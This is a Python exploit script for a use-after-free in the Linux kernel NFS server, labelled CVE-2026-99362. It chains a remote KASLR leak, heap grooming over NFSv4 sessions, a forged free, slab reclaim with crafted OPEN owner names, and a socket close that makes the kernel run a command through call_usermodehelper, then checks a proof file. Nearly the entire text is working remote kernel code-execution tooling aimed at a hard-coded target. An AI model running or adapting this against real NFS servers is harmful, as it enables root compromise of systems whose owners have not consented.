#!/usr/bin/env python3
"""blocked_chain: end-to-end CVE-2026-99362 for targets where mountd serves
auth.unix.gid (slot creds carry the server's cached group_info).

Phase S  TF-A remote slide (no kcore).
Phase V  reliable conn-page acquisition: fill96(96) -> guard -> connect N
         transports and BIND them to the guard (accept/xprt pages allocated
         BEFORE the slot page) -> victim via new_slot_session (single slot
         page) -> discovery/wire map/arm -> bind the transports to the victim
         in batches, re-leaking page+1 after every batch until X+1 is a
         kmalloc-64 page full of conns.
Phase L  free A with a forged cr_principal, then create single-slot sessions
         until a fresh conn lands at A; X = that socket.
Phase R  free T,S,A; reclaim with 64-byte OPEN owner names (layout A/S/T);
         verify from the live page+1 leak.
Phase T  close X only -> call_xpt_users -> cb=call_usermodehelper_exec_work.
"""
import os
import resource
import struct
import sys

try:
    _soft, _hard = resource.getrlimit(resource.RLIMIT_NOFILE)
    resource.setrlimit(resource.RLIMIT_NOFILE, (_hard, _hard))
except Exception:                                       # noqa: BLE001
    pass

HOST = "10.0.3.50"
PORT = 2049
_SLIDE = None                     # run(slide=...) skips phase S when set
NV = int(os.environ.get("BC_NV", "6"))
NPRE = int(os.environ.get("BC_PRE", "256"))
BATCH = int(os.environ.get("BC_BATCH", "64"))
SL_N = int(os.environ.get("BC_SL_N", "4"))
NO_TRIGGER = os.environ.get("BC_NO_TRIGGER", "0") in ("1", "yes", "true")
NONCE0 = int(os.environ.get("BC_NONCE", "0x5A5A"), 0)
OPEN_BATCH = max(1, int(os.environ.get("BC_OPEN_BATCH", "8")))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402
import slide2 as S2        # noqa: E402

SLOTS = 42
CACHED = 100
PAGE_OFF = 0x1000 - (0xF60 + 0x47)          # 89


def log(msg):
    print("[bc] %s" % msg, flush=True)


def u64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def solve_page_base(page1):
    votes = {}
    for i in range(0, len(page1) - 8, 8):
        v = u64(page1, i)
        if not (0xFFFF800000000000 <= v < 0xFFFFFF0000000000):
            continue
        off = v & 0xFFF
        if off % 0x40:
            continue
        b = v - off
        if b & 0xFFF == 0:
            votes[b] = votes.get(b, 0) + 1
    if not votes:
        return None, 0
    b, n = max(votes.items(), key=lambda kv: kv[1])
    return b, n


def conns_of(page1, base):
    out = []
    for o in range(0, len(page1) - 0x40 + 1, 0x40):
        c = C2.is_conn(page1, o)
        if c is None:
            continue
        c["o"] = o
        c["addr"] = base + o
        out.append(c)
    return out


def pick_ABC(page1, base):
    cs = {c["o"]: c for c in conns_of(page1, base)}
    for o in sorted(cs):
        if o + 0x80 + 0x40 > len(page1):
            continue
        if (o + 0x40) not in cs or (o + 0x80) not in cs:
            continue
        c = cs[o]
        return dict(o=o, A=base + o, S=base + o + 0x40, T=base + o + 0x80,
                    conn=c)
    return None


def pb32(x):
    return struct.pack(">I", x & 0xFFFFFFFF)


def bind_tx(cx, sid):
    try:
        st, body, _f = cx.call(Z.compound(b"", [pb32(Z.OP_BIND_CONN) + sid
                                               + pb32(1) + pb32(0)]),
                               label="bind")
    except Exception:                                    # noqa: BLE001
        return False
    ops = Z.walk(body)[1]
    return bool(st == Z.E_OK and ops and not ops[0][1])


class Groom:
    def __init__(self, ch):
        self.ch = ch
        self.guard = None
        self.pre = []

    def setup(self):
        ch = self.ch
        self.guard, _c, _r = ch.cn.create_session(CACHED, SLOTS, "guard0")
        self.pre = T._s1_pre_conns(ch, NPRE)
        warm = sum(1 for c in self.pre if bind_tx(c, self.guard))
        log("setup: guard=%s transports=%d warmed=%d" %
            (self.guard.hex()[:12], len(self.pre), warm))
        if os.environ.get("BC_FILL_AFTER"):
            n = int(os.environ.get("BC_FILL_AFTER"))
            made = ch.fill96(n=n, why="after warm")
            log("setup: fill96(%d) after warm -> %d" % (n, made))

    def new_victim(self, tag):
        ch = self.ch
        try:
            sid, cached, reqs = ch.new_slot_session(CACHED, SLOTS, tag)
        except Exception as exc:                         # noqa: BLE001
            log("%s CREATE failed: %r" % (tag, exc))
            return None
        if cached != CACHED or reqs < SLOTS:
            log("%s granted %d/%d" % (tag, cached, reqs))
            return None
        ch.prime_null(sid, SLOTS)
        ch.succm[sid] = {i: None for i in range(SLOTS)}
        ch.pairs[sid] = []
        found = ch.discover(sid, SLOTS, ch.succm[sid])
        if found < 4:
            log("%s discovery only %d pairs" % (tag, found))
            return None
        off, blob, info = T.wire_map(ch, sid, SLOTS)
        if not off:
            log("%s no wire map %r" % (tag, info))
            return None
        ch.map_offsets(sid, off)
        idx = {o: i for i, o in off.items()}
        w0, t0 = idx.get(0xF00), idx.get(0xF60)
        if w0 is None or t0 is None:
            log("%s no 0xF00/0xF60 pair" % tag)
            return None
        ch.arm_candidate(sid, w0)
        try:
            blob, full = T.replay_window(ch, sid, t0, label=tag + "win")
        except Exception as exc:                         # noqa: BLE001
            log("%s baseline replay failed: %r" % (tag, exc))
            return None
        log("%s armed sid=%s pairs=%d" % (tag, sid.hex()[:12], found))
        return dict(sid=sid, off=off, idx=idx, w0=w0, t0=t0, blob=blob)

    def releak(self, v, why):
        blob, full = T.replay_window(self.ch, v["sid"], v["t0"],
                                     label="rel_" + why)
        return blob[PAGE_OFF:]

    def chase(self, v, tag):
        """Batch-bind pre transports until page+1 becomes a kmalloc-64 conn
        page (early: as soon as >=4 conns give a base vote).  Returns the page,
        its base and the set of conn offsets present."""
        ch = self.ch
        binds = 0
        try:
            p0 = self.releak(v, tag + "_base")
        except Exception as exc:                         # noqa: BLE001
            log("%s baseline releak failed: %r" % (tag, exc))
            return None
        pre = set(c["o"] for c in conns_of(p0, 0))
        for i in range(0, len(self.pre), BATCH):
            for t in self.pre[i:i + BATCH]:
                if bind_tx(t, v["sid"]):
                    binds += 1
                    ch.socks.append(t)
            try:
                p1 = self.releak(v, "%s_%d" % (tag, binds))
            except Exception as exc:                     # noqa: BLE001
                log("%s releak after %d binds failed: %r" % (tag, binds, exc))
                return None
            cs0 = {c["o"]: c for c in conns_of(p1, 0)}
            nconn = len(cs0)
            nvict = sum(1 for c in cs0.values() if not c["singleton"])
            base, votes = solve_page_base(p1)
            log("%s binds=%d conns=%d victim=%d base=%s votes=%d" %
                (tag, binds, nconn, nvict,
                 None if base is None else hex(base), votes))
            # guard-session conns are singletons; victim-session conns are
            # not (their pre transport already carries a guard conn).  Only a
            # page with victim conns is a drain page we may use.
            fresh = [o for o in cs0 if o not in pre]
            if (nvict >= 1 and fresh and nconn <= 48
                    and base is not None and votes >= 4):
                old = set(c["o"] for c in conns_of(p1, base))
                log("%s drain page: %d new conn(s), %d conn(s), %d free-ish" %
                    (tag, len(fresh), nconn, 64 - nconn))
                return p1, base, old
        return None

    def disarm(self, v):
        try:
            T.store_sweep(self.ch, v["sid"], v["w0"], Z.build_disarm(),
                          "disarm", 1)
        except Exception as exc:                         # noqa: BLE001
            log("disarm failed: %r" % (exc,))


def _read_via(ch, carrier, dirfh, tag):
    """lookup 'r', open it read-only (correct OPEN4args: share_access=1,
    op_create=NOCREATE, claim=CLAIM_FH, no trailing word), READ it."""
    fh = ch.cn.lookup_fh(carrier, dirfh, b"r")
    if not fh:
        return None
    owner = (tag % (int(__import__("time").time()) & 0xFFFF)).encode()
    opopen = (Z.p32(Z.OP_OPEN) + Z.p32(0) + Z.p32(1) + Z.p32(0)
              + Z.p64(ch.cn.cid) + Z.opaque(owner) + Z.p32(0) + Z.p32(4))
    ch.cn.seq += 1
    st, body, _f = ch.cn.call(
        [Z.op_sequence(carrier, ch.cn.seq, 0, 0),
         Z.p32(Z.OP_PUTFH) + Z.opaque(fh), opopen],
        cred=Z.cred_unix(0, 0), label="proof_open")
    sid = next((body[o:o + 16] for n, s2, o in Z.walk(body)[1]
                if n == Z.OP_OPEN and not s2), None)
    if not sid:
        return None
    ch.cn.seq += 1
    _st2, body, _f = ch.cn.call(
        [Z.op_sequence(carrier, ch.cn.seq, 0, 0),
         Z.p32(Z.OP_PUTFH) + Z.opaque(fh), Z.op_read(sid)],
        cred=Z.cred_unix(0, 0), label="proof_read")
    return b"".join(body[o + 8:o + 8 + Z.d32(body, o + 4)]
                    for n, s2, o in Z.walk(body)[1]
                    if n == Z.OP_READ and not s2)


def read_proof_carrier(ch, car):
    try:
        return _read_via(ch, car["carrier"], car["dirfh"], "pcar%05d")
    except Exception:                                    # noqa: BLE001
        return None


def read_proof_ok():
    """Fresh client with a real RECLAIM_COMPLETE, then _read_via."""
    c = Z.Client(HOST, PORT, {}, "proof")
    try:
        carrier, _c, _r = c.create_session(CACHED, 4, "proof")
        c.seq += 1
        c.call([Z.op_sequence(carrier, c.seq, 0, 0),
                C2.op_reclaim_complete()], label="proof_rc")
        dirfh = c.export_fh(carrier)
        if not dirfh:
            return None
        return _read_via(c, carrier, dirfh, "pfresh%05d")
    except Exception:                                    # noqa: BLE001
        return None
    finally:
        try:
            c.t.close()
        except Exception:                                # noqa: BLE001
            pass


def setup_carrier(ch):
    carrier, cached, reqs = ch.cn.create_session(CACHED, 4, "carrier")
    ch.cn.seq += 1
    st, body, _f = ch.cn.call([Z.op_sequence(carrier, ch.cn.seq, 0, 0),
                               C2.op_reclaim_complete()],
                              label="reclaim_complete")
    log("carrier reclaim_complete -> %s" % (Z.status_name(st),))
    dirfh = ch.cn.export_fh(carrier)
    fh = (ch.cn.lookup_fh(carrier, dirfh, b"LISEZMOI.txt")
          or ch.cn.lookup_fh(carrier, dirfh, b"r"))
    if fh is None:
        raise Z.Abort("no usable file handle in the export")
    polls = ch.cn.wait_grace(carrier, fh, ch.cn.cid)
    log("carrier export fh=%s grace polls=%d" % (fh.hex()[:16], polls))
    return dict(carrier=carrier, dirfh=dirfh, fh=fh)


def op_open_name(ch, car, want, name, nonce):
    b = bytearray(want[name])
    o, n = C2.STAMP_AREA[name]
    if n == 4:
        struct.pack_into("<I", b, o, nonce & 0xFFFFFFFF)
    else:
        struct.pack_into("<Q", b, o, nonce & 0xFFFFFFFFFFFFFFFF)
    st, _stateid = ch.cn.open_fh(car["carrier"], car["fh"], ch.cn.cid,
                                 bytes(b))
    if st != Z.E_OK:
        raise Z.Abort("OPEN failed with %d" % st)


def holds(page1, off, want, name):
    if off + 64 > len(page1):
        return False
    return C2.chunk_matches(page1[off:off + 64], want[name], name)


def _run():
    ov = os.environ.get("BC_SLIDE", "")
    if _SLIDE is not None:
        slide = _SLIDE
        log("phase S skipped: slide=%#x (from the preserved path)" % slide)
    elif ov:
        slide = int(ov, 0)
        log("phase S skipped: slide=%#x (override)" % slide)
    else:
        log("phase S: remote slide")
        chs = T._new_chain()
        chs.fill96(why="slide")
        slide, _sv = T.remote_slide(chs, SL_N)
        T._drop_chain(chs)
    if slide is None:
        log("ABORT: no KASLR slide")
        return 2
    log("slide=%#x _text=%#x cumh=%#x" %
        (slide, C2.KTEXT + slide, C2.KTEXT + slide + C2.CUMH_OFF))

    ch = T._new_chain()
    if not os.environ.get("BC_FILL_AFTER"):
        ch.fill96(n=int(os.environ.get("BC_FILL", "96")), why="blocked victim")
    g = Groom(ch)
    g.setup()
    target = None
    page1 = None
    for k in range(NV):
        try:
            v = g.new_victim("tgt%02d" % k)
        except Exception as exc:                         # noqa: BLE001
            log("tgt%02d exception: %r" % (k, exc))
            continue
        if v is None:
            continue
        res = g.chase(v, "tgt%02d" % k)
        if res is not None:
            page1, base, old = res
            target = dict(v)
            target.update(base=base, old=old)
            log("conn page base=%s with %d conn(s)" % (None if base is None else hex(base), len(old)))
            break
        g.disarm(v)
    if target is None:
        log("ABORT: no conn page in %d victim(s)" % NV)
        return 3

    pairs = []
    succ = ch.succ_of(target["sid"])
    for off in sorted(target["off"].values()):
        w = target["idx"][off]
        t = succ.get(w)
        if t is not None and off < 0xF00:
            pairs.append((off, w, t))
    if not pairs:
        log("ABORT: no forge pair")
        return 4
    _o, fw, ft = pairs[0]

    def releak(why):
        return g.releak(target, why)

    # ---- phase L: a fresh transport's conn lands in X+1's free slot; its
    # xprt has only that conn, and the S/T neighbours belong to pre
    # transports we never close, so only X is closed at the trigger.
    base, old = target["base"], target["old"]
    A = S = Tt = o = None
    lander = lc = None
    for i in range(int(os.environ.get("BC_NEWA", "16"))):
        try:
            t = Z.Transport(HOST, PORT, ch.stats, "newA%d" % i)
        except Exception as exc:                         # noqa: BLE001
            log("newA %d connect failed: %r" % (i, exc))
            continue
        if not bind_tx(t, target["sid"]):
            log("newA %d bind failed" % i)
            t.close()
            continue
        p1 = releak("newA")
        if base is None:
            b2, v2 = solve_page_base(p1)
            if b2 is not None and v2 >= 4:
                base = b2
                log("newA %d: base=%#x votes=%d" % (i, b2, v2))
        if base is None:
            old |= set(c["o"] for c in conns_of(p1, 0))
            continue
        cs = {c["o"]: c for c in conns_of(p1, base)}
        new = [c for c in cs.values() if c["o"] not in old]
        good = []
        for c in new:
            o2 = c["o"]
            if not (c["singleton"] and c["xpt_off"] in (0x1D8,
                                                        C2.XPT_USERS_OFF)):
                continue
            if o2 + 0x80 + 0x40 > len(p1):
                continue
            if (o2 + 0x40) in cs or (o2 + 0x80) in cs:
                continue
            good.append(c)
        if good:
            lc = good[0]
            o = lc["o"]
            A, S, Tt = base + o, base + o + 0x40, base + o + 0x80
            lander = t
            log("newA %d: conn at %#x (off %#x) xp=%#x free neighbours" %
                (i, A, o, lc["xp"]))
            ch.socks.append(t)
            break
        log("newA %d: %d new conn(s), no usable triple" % (i, len(new)))
        old |= set(cs)
        ch.socks.append(t)
    if lander is None:
        log("ABORT: no fresh conn landed in X+1")
        return 5
    log("TARGET A=%#x S=%#x T=%#x conn xp=%#x nx=%#x pr=%#x ses=%#x" %
        (A, S, Tt, lc["xp"], lc["nx"], lc["pr"], lc["ses"]))

    car = setup_carrier(ch)
    nonce = NONCE0
    links = dict(pers=lc["pers"], persp=lc["persp"], nx=lc["nx"], pr=lc["pr"])
    want = dict(
        A=C2.build_layout_A(links, lc["xp"], ses=None, slide=slide,
                            stamp=nonce & 0xFFFFFF),
        S=C2.build_layout_S(Tt, 0, slide=slide, stamp=nonce),
        T=C2.build_layout_T(Tt, 0, Z.CMD, slide=slide, stamp=nonce))
    log("layouts: cumh=%#x sh=%#x T=%#x" %
        (C2.KTEXT + slide + C2.CUMH_OFF, C2.KTEXT + slide + C2.SH_OFF, Tt))

    # S/T are FREE chunks of the freshly allocated page (no owner): never
    # kfree them (a second free would be a double free).  Only A is live.
    #
    # The freed conn A is still linked from its session (se_conns) and its
    # transport (xpt_users); the nfsd laundromat walks it within about a
    # second and spins on the freed object (measured soft lockup in
    # laundromat_main), so A must be reallocated IMMEDIATELY after the free.
    # SLUB guarantees that only when the slab was full: freeing then puts the
    # page on the cpu partial list, and the next kmalloc-64 pops A.  Fill the
    # page first: reclaim the free neighbours S/T, then drain the rest of the
    # page's freelist (once S/T are ours the page is the active cpu slab, so
    # the following 64 allocations exhaust it).
    offs = dict(A=o, S=o + 0x40, T=o + 0x80)
    addrs = dict(A=A, S=S, T=Tt)
    budget = int(os.environ.get("BC_OPENS", "1200"))
    sent = 0

    def spray(name, n=1):
        nonlocal nonce, sent
        for _ in range(n):
            op_open_name(ch, car, want, name, nonce)
            nonce += 1
            sent += 1

    def repair(name):
        d = p1[offs[name]:offs[name] + 64]
        if not any(C2.chunk_matches(d, want[k], k) for k in ("A", "S", "T")):
            return
        try:
            T.kfree_via_forge(ch, target["sid"], fw, ft,
                              addrs[name], "repair" + name)
            log("repair: freed wrong-layout chunk at %s=%#x" %
                (name, addrs[name]))
        except Exception as exc:                         # noqa: BLE001
            log("repair kfree %s failed: %r" % (name, exc))

    p1 = releak("prefill")
    while True:
        miss_fill = [n for n in ("S", "T")
                     if not holds(p1, offs[n], want, n)]
        if not miss_fill or sent >= budget // 3:
            break
        for name in miss_fill:
            repair(name)
            spray(name)
        p1 = releak("prefill")
    if miss_fill:
        log("ABORT: could not pre-fill S/T (%s)" % miss_fill)
        return 6
    log("prefilled S/T after %d OPEN(s); draining the page" % sent)
    spray("A", 64)
    T.kfree_via_forge(ch, target["sid"], fw, ft, A, "freeA")
    log("kfree A=%#x (page drained)" % A)
    # A is the head of the freed slab: grab it without any intermediate RPC.
    spray("A", OPEN_BATCH)
    p1 = releak("freed")
    rounds = 0
    while True:
        missing = [n for n in ("A", "S", "T")
                   if not holds(p1, offs[n], want, n)]
        if not missing:
            break
        rounds += 1
        if sent >= budget:
            log("ABORT: reclaim budget exhausted (%d OPENs, missing %s)" %
                (sent, missing))
            return 6
        for name in ("A", "S", "T"):
            d = p1[offs[name]:offs[name] + 64]
            if holds(p1, offs[name], want, name):
                continue
            # a live chunk holding a wrong layout: free it before re-spraying
            wrong = any(C2.chunk_matches(d, want[k], k)
                        for k in ("A", "S", "T"))
            if wrong:
                try:
                    T.kfree_via_forge(ch, target["sid"], fw, ft,
                                      addrs[name], "repair" + name)
                    log("repair: freed wrong-layout chunk at %s=%#x" %
                        (name, addrs[name]))
                except Exception as exc:                 # noqa: BLE001
                    log("repair kfree %s failed: %r" % (name, exc))
            # Burst: a sparse page (kfree A does not make a *full* slab)
            # is reached only after the other kmalloc-64 partial pages are
            # consumed.  Spray several owner names per round instead of one,
            # so the free list is walked quickly.
            for _ in range(max(1, OPEN_BATCH)):
                op_open_name(ch, car, want, name, nonce)
                nonce += 1
                sent += 1
        p1 = releak("reclaim")
        if rounds % 4 == 0:
            log("reclaim round %d: sent=%d missing=%s" % (rounds, sent,
                                                          missing))
    log("A/S/T hold their layouts after %d OPEN(s), %d round(s)" %
        (sent, rounds))

    a_chunk = p1[o:o + 64]
    s_chunk = p1[o + 0x40:o + 0x80]
    t_chunk = p1[o + 0x80:o + 0xC0]
    C2.assert_trigger_ready(a_chunk, s_chunk, t_chunk, A, S, Tt, lc["xp"],
                            slide, Z.CMD)
    log("pre-flight OK: cb=%#x head=%#x" %
        (u64(a_chunk, 0x28), lc["xp"] + C2.XPT_USERS_OFF))
    if NO_TRIGGER:
        log("NO_TRIGGER: stopping before close(X)")
        return 0

    log("closing socket X only")
    lander.close()
    import time
    data = None
    deadline = time.time() + float(os.environ.get("BC_PROOF_WAIT", "30"))
    while time.time() < deadline and not data:
        data = read_proof_carrier(ch, car) or read_proof_ok()
        if not data:
            time.sleep(1.0)
    ok = bool(data and Z.MARKER in data)
    log("proof=%r -> %s" % (data, "PASS" if ok else "FAIL"))
    return 0 if ok else 1


def run(host, port, slide=None):
    """Entry point for the shipped endgame: the preserved chain detected a
    blocked target (gid_census) and already voted the KASLR slide."""
    global HOST, PORT, _SLIDE
    HOST, PORT, _SLIDE = host, int(port), slide
    return _run()


def main(argv=None):
    argv = list(sys.argv[1:] if argv is None else argv)
    os.environ.setdefault("TF_QUIET", "0")
    os.environ.setdefault("TF_KC", "0")
    host = argv[0] if argv else "10.0.3.50"
    port = int(argv[1]) if len(argv) > 1 else 2049
    ov = os.environ.get("BC_SLIDE", "")
    global HOST, PORT
    HOST, PORT = host, port
    _SLIDE_ = int(ov, 0) if ov else None
    global _SLIDE
    _SLIDE = _SLIDE_
    return _run()


if __name__ == "__main__":
    sys.exit(main())
